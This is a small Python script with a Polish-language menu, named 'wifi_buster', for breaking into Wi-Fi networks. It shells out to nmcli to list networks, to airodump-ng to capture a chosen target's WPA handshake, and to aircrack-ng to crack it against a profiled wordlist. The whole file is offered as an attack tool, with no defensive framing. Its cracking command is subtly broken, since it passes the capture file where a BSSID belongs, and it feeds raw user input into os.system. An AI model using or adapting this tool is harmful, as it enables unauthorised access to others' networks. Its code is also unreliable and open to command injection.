import os
import subprocess

def scan_networks():
    print("[*] Skanowanie sieci Wi-Fi...")
    os.system("nmcli dev wifi list")

def capture_handshake(interface="wlan0", target_bssid="", target_channel=""):
    print(f"[*] Próba przechwycenia handshake z {target_bssid}...")
    os.system(f"airodump-ng --bssid {target_bssid} -c {target_channel} -w handshakes --write-interval 1 {interface}")

def crack_handshake(handshake_file, wordlist="profiled_wifi_wordlist.txt"):
    print("[*] Próba złamania handshake...")
    os.system(f"aircrack-ng -w {wordlist} -b {handshake_file}")

def main():
    print("wifi_buster - Moduł łamania Wi-Fi")
    print("1 - Skanuj sieci Wi-Fi")
    print("2 - Przechwyć handshake")
    print("3 - Złam handshake")
    print("0 - Wyjście")

    while True:
        choice = input(">> ")

        if choice == "1":
            scan_networks()
        elif choice == "2":
            iface = input("Interfejs (np. wlan0): ")
            bssid = input("BSSID celu: ")
            channel = input("Kanał: ")
            capture_handshake(iface, bssid, channel)
        elif choice == "3":
            handshake_file = input("Plik handshake (np. handshakes-01.cap): ")
            crack_handshake(handshake_file)
        elif choice == "0":
            break
        else:
            print("Nieznana opcja.")

if __name__ == "__main__":
    main()
